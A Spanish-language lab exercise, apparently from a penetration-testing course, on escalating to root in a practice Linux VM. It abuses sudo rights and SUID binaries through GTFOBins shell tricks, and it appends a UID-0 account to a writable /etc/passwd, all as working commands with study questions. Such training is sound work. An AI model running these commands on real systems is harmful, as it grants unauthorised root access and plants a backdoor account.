# 🏋️ Ejercicio 02: sudo y SUID con GTFOBins

**Tiempo:** 60 min · **Blanco:** sala de Linux PrivEsc o VM preparada

---

## 🎯 Objetivo

Escalar a root abusando de sudo y de binarios SUID.

## Paso 1: sudo -l

```bash
sudo -l
```

**Responde:**
- ¿Qué puedes ejecutar como root sin contraseña?

## Paso 2: Escala con GTFOBins (sudo)

Busca el binario en **gtfobins.github.io**, sección *Sudo*. Ejemplo con `find`:

```bash
sudo find . -exec /bin/sh \; -quit
id        # ¿root?
```

**Responde:**
- ¿Lograste root? ¿Qué trick de GTFOBins usaste?

## Paso 3: Binarios SUID

```bash
find / -perm -4000 -type f 2>/dev/null
```

Toma uno que esté en GTFOBins (sección *SUID*) y escálalo:

```bash
# Ejemplo si /usr/bin/find es SUID
/usr/bin/find . -exec /bin/sh -p \; -quit
id
```

**Responde:**
- ¿Qué binario SUID explotaste? ¿Por qué `-p`?

## Paso 4: /etc/passwd escribible (si aplica)

Si `/etc/passwd` fuera escribible:

```bash
openssl passwd 'nueva'      # genera un hash
echo 'hacker:<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker                   # UID 0
```

**Responde:**
- ¿Por qué un `/etc/passwd` escribible es root instantáneo?

---

## ✅ Al terminar

- [ ] Escalé con un binario de GTFOBins vía sudo
- [ ] Escalé con un binario SUID
- [ ] Entiendo por qué cada truco da root

[← Enumeración](01-enumeracion.md) · [Siguiente: cron y PATH →](03-cron-path-caps.md)